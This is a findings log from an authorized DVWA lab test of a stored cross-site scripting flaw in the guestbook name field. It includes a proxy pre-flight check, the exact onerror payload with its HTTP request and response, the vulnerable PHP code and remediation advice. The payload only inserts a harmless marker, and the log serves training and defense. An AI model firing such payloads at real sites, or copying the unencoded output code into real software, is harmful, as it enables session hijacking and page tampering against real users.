# Findings Log — DVWA Stored Cross Site Scripting (XSS), Security: Low

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/xss_s/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Stored Cross Site Scripting (XSS)
- DVWA page id: xss_s
- Security level: low
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — MCP/Burp pre-flight validated for the XSS engagement
- Phase: scope-and-authorization / recon
- Status: confirmed
- Severity: info
- Target/endpoint: Kali MCP server, Burp MCP, Burp proxy listener, DVWA base URL
- Timestamp: 2026-08-18T09:29:31Z
- Description: Pre-flight completed before touching the DVWA XSS modules. Kali API server is reachable and healthy, although it reports all_essential_tools_available=false with dirb/gobuster/nikto/nmap unavailable. Burp MCP is reachable, a fresh canary sent from Kali through the Burp proxy landed in Burp proxy history, and DVWA responded through the proxy at the expected base URL.
- Evidence:
  - Command: mcp__kali__server_health
  - Output: status=healthy; message="Kali Linux Tools API Server is running"; all_essential_tools_available=false; tools_status dirb=false gobuster=false nikto=false nmap=false
  - Command: mcp__burp__get_proxy_http_history(count=1, offset=0)
  - Output: successful response from proxy history API (Burp MCP reachable)
  - Command: mcp__kali__execute_command: curl -m 12 -s -x http://[REDACTED_INTERNAL_IP]:8080 -o /dev/null -w '%{http_code}' http://example.com/diag-canary-20260818-xss
  - Output: 404
  - Command: mcp__burp__get_proxy_http_history_regex(count=5, offset=0, regex=diag-canary-20260818-xss)
  - Output: request GET /diag-canary-20260818-xss HTTP/1.1 present in Burp history with HTTP/1.1 404 Not Found response
  - Command: mcp__kali__execute_command: curl -m 12 -s -x http://[REDACTED_INTERNAL_IP]:8080 -i http://[REDACTED_INTERNAL_IP]/dvwa/login.php | head -40
  - Output: HTTP/1.1 200 OK from Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12; title Login :: Damn Vulnerable Web Application (DVWA)
- Impact: establishes auditable proxy coverage and confirms the target is reachable in the expected state before testing.
- Remediation: n/a

## F-002 — Stored XSS in guestbook `txtName` field
- Phase: vuln-analysis / exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/xss_s/
- Timestamp: 2026-08-18T09:29:31Z
- Description: At security level LOW the guestbook stores attacker-controlled `txtName` values and later renders them without output encoding. The exact `<img ... onerror=...>` payload was persisted and executed when the guestbook rendered, producing the browser-side `SXSS` marker.
- Evidence:
  - Command: proxied DVWA request/response recorded in [evidence/http-proof.txt](evidence/http-proof.txt)
  - Output: Browser evidence: `document.querySelector("#xssproof").textContent` returned `SXSS` after the guestbook rendered.
  - Screenshots:

    ![F-002 payload state](evidence/2026-08-18_F-002_payload_form.png)

    ![F-002 result state](evidence/2026-08-18_F-002_result.png)
- Reproduction (step-by-step):
  1. Log in to DVWA as `admin/password`.
  2. Set the security level to `low`.
  3. Open Stored Cross Site Scripting (XSS).
  4. Use the exact payload/input below.
  5. Submit the request or load the exact browser URL.
  6. Observe the proving behavior described below.
- Exact successful payload/input:

  ```text
  <img src=x onerror="document.body.insertAdjacentHTML('beforeend','<div id=xssproof>SXSS</div>')">
  ```

HTTP Request
```http
POST /dvwa/vulnerabilities/xss_s/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Content-Type: application/x-www-form-urlencoded
Cookie: [authenticated DVWA session; security=low]

txtName=<img src=x onerror="document.body.insertAdjacentHTML('beforeend','<div id=xssproof>SXSS</div>')">&mtxMessage=stored check&btnSign=Sign Guestbook
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...

<div id="guestbook_comments">Name: <img src=x onerror="document.body.insertAdjacentHTML('beforeend','<div id=xssproof>SXSS</div>')"><br />Message: stored check<br /></div>
```

- Why this evidence proves the finding: Browser evidence: `document.querySelector("#xssproof").textContent` returned `SXSS` after the guestbook rendered.
- Vulnerable code:

```php
if( isset( $_POST[ "btnSign" ] ) ) {
    $message = trim( $_POST[ "mtxMessage" ] );
    $name    = trim( $_POST[ "txtName" ] );
    $message = stripslashes( $message );
    $message = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $message );
    $name = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $name );
    $query  = "INSERT INTO guestbook ( comment, name ) VALUES ( '$message', '$name' );";
}
...
while( $row = mysqli_fetch_row( $result ) ) {
    $name    = $row[0];
    $comment = $row[1];
    $guestbook .= "<div id=\"guestbook_comments\">Name: {$name}<br />" . "Message: {$comment}<br /></div>\n";
}
```
- Why it is vulnerable: The server stores attacker HTML and later emits it back into the page without encoding. Database escaping prevents SQL injection, not XSS.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\xss_s\source\low.php`; `D:\xampp\htdocs\dvwa\dvwa\includes\dvwaPage.inc.php` (guestbook renderer)
- Impact: Persistent script execution against future visitors, including administrators, with the ability to alter page content and execute arbitrary JavaScript in the application origin.
- Remediation: Perform context-appropriate output encoding on every untrusted value before it reaches the browser; avoid blacklist-based filtering; validate inputs only as a secondary control; and keep dangerous inline script/event-handler sinks out of templates.
